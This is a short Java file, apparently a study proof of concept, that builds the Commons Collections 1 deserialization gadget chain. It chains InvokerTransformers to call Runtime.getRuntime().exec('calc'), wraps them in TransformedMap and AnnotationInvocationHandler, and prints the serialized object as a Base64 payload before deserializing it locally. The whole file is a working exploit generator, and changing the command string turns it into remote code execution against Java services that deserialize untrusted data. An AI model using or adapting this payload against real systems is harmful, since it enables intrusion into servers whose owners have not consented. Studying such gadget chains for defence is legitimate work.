package CC1;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.util.HashMap;
import java.util.Map;
import utils.Deserializer;
import utils.Serializer;
import org.apache.commons.codec.binary.Base64;

public class teat {
public static void main(String[] args) throws Exception {
    Transformer[] Transformers=new Transformer[]{
            new ConstantTransformer(Runtime.class),
            new InvokerTransformer("getDeclaredMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
            new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
            new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})

    };
    ChainedTransformer chainedTransformer= new ChainedTransformer(Transformers);
    HashMap<Object,Object> map=new HashMap<>();
    map.put("value","123");


    Map<Object,Object> transformedmap= TransformedMap.decorate(map,null,chainedTransformer);

    Class ad=Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
    Constructor aaa=ad.getDeclaredConstructor(Class.class,Map.class);
aaa.setAccessible(true);
    Object o=aaa.newInstance(Target.class,transformedmap);
    byte[] serialize = Serializer.serialize(o);
    String base64Encoded = Base64.encodeBase64String(serialize);
    System.out.println("Base64 Payload:\n" + base64Encoded);
    Object deserialize = Deserializer.deserialize(serialize);
    System.out.println(deserialize);
}}
